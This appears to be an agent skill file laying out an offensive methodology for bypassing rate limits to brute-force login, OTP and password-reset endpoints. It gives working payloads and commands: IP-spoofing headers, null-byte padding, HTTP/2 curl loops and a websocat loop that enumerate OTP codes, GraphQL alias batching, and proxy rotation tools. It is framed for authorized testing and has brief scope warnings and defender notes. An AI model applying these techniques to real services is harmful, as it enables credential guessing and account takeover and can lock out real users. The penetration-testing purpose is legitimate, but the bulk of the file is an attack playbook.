---
name: offensive-rate-limit-bypass
description: "Rate-limit and throttling bypass methodology for login, OTP, password-reset, and API brute force. Covers endpoint aliases, null-byte/whitespace padding, IP-spoof headers, header/UA/cookie rotation, parameter noise, HTTP/2 multiplexing, GraphQL aliases/batching, bulk REST wrappers, sliding-window timing, WebSocket/gRPC upgrade escape, and CDN PoP-sharded counters. Use when Intruder hits 429/lockout or OTP/login attempts are capped."
---

# Rate Limit Bypass — Offensive Testing Methodology

> **Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.**

Throttles protect auth and expensive APIs. Most limiters key on IP, path, account, or TCP connection — each keying choice creates bypasses. Stay in scope; aggressive distributed brute force may be out of policy.

## Quick Workflow

1. Trigger the limit; note status (`429`/`401`), headers (`Retry-After`, `X-RateLimit-*`), and whether **valid** OTP still returns `200`
2. Identify key: IP vs path vs user vs connection
3. Apply matching bypass (headers, path variants, HTTP/2, GraphQL batch, proxies)
4. Confirm throughput increase without false “success” noise
5. Document residual risk (account lockout vs silent accept)

---

## Classic bypasses

### Endpoint / case aliases

```text
/api/v3/sign-up  /api/v1/sign-up  /api/sign-up
/SignUp  /sing-up  /resetpwd vs /reset-password
```

### Whitespace / null padding in params

```http
code=1234%0a
email=victim@x.com%00
code=1234%09
```

Each variant may count as a fresh bucket.

### IP origin headers

```http
X-Forwarded-For: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
# Double header
X-Forwarded-For:
X-Forwarded-For: 127.0.0.1
```

Rotate values per request (Intruder / Turbo Intruder).

### Rotate other identifiers

User-Agent, cookies, `Authorization` secondary tokens, Accept-Language — if limiter fingerprints them.

### Extra / junk query params

```text
/resetpwd?x=1
/resetpwd?x=2
```

Gateways that key on full URL+params treat each as unique.

### Re-auth mid-attack

Login / refresh session every N tries (Pitchfork) if counter resets on auth.

### Proxies / IP pools

FireProx (API Gateway per-request IPs), IPRotate, residential/proxy lists — for IP-keyed limits only.

### Split across accounts/sessions

Per-account buckets → distribute guesses.

### Don’t stop at 429

Sometimes invalid → `401`/`429` but **correct OTP still `200`**. Probe the real value after “limit exceeded”.

---

## Modern high-throughput tricks

### HTTP/2 multiplexing

Many limiters count connections, not streams:

```bash
seq 1 100 | xargs -I@ -P0 curl -k --http2-prior-knowledge -X POST \
  -H 'Content-Type: application/json' \
  -d '{"code":"@"}' https://TARGET/api/v2/verify
```

Turbo Intruder: raise `requestsPerConnection`.

### GraphQL aliases / batching

```graphql
mutation {
  a: verify(code:"111111") { token }
  b: verify(code:"222222") { token }
  c: verify(code:"333333") { token }
}
```

One HTTP request, many attempts — see which alias succeeds.

### Bulk / batch REST

```json
[
  {"path":"/login","method":"POST","body":{"user":"bob","pass":"1"}},
  {"path":"/login","method":"POST","body":{"user":"bob","pass":"2"}}
]
```

### Sliding window timing

Burst at end of window (`X-RateLimit-Reset`) then immediately again → ~2× quota.

### WebSocket / gRPC after upgrade

WAF often rates only the handshake; frames afterward unlimited:

```bash
seq -w 000000 000999 | websocat -n wss://TARGET/api/verify-ws
```

### CDN PoP-sharded counters

Counters local to PoP (e.g. Cloudflare) → rotate egress regions/proxies to multiply quota.

---

## Tooling

| Tool | Use |
|------|-----|
| Burp Intruder + IPRotate | Header/IP rotation |
| Turbo Intruder | HTTP/2 concurrency |
| FireProx | Ephemeral AWS IPs |
| hashtag-fuzz | Header randomization + proxy RR |

---

## Detection / Defender View

- Key on stable identity (account + IP + device), not only TCP connection
- Apply limits inside GraphQL resolvers and batch handlers, not only edge path
- Rate WebSocket/gRPC messages, not just upgrade
- Global counters across PoPs for auth endpoints; generic errors on lockout

---

## Engagement Cheatsheet

```text
1) Hit limit; capture Reset headers; test valid code still works
2) Path aliases + %0a padding + XFF rotation
3) HTTP/2 multi-stream or GraphQL aliases
4) Try WS/gRPC twin endpoint
5) Proxy/PoP rotation if still IP-bound
6) Stay in RoE — OTP spray can lock real users
```

---

## Key References

- HackTricks: `pentesting-web/rate-limit-bypass.md`
- PortSwigger — GraphQL aliasing / HTTP/2 research
- Cloudflare — rate limiting & WebSocket notes
- Related: `offensive-auth-bypass`, `offensive-graphql`, `offensive-account-takeover`, `offensive-2fa-bypass`
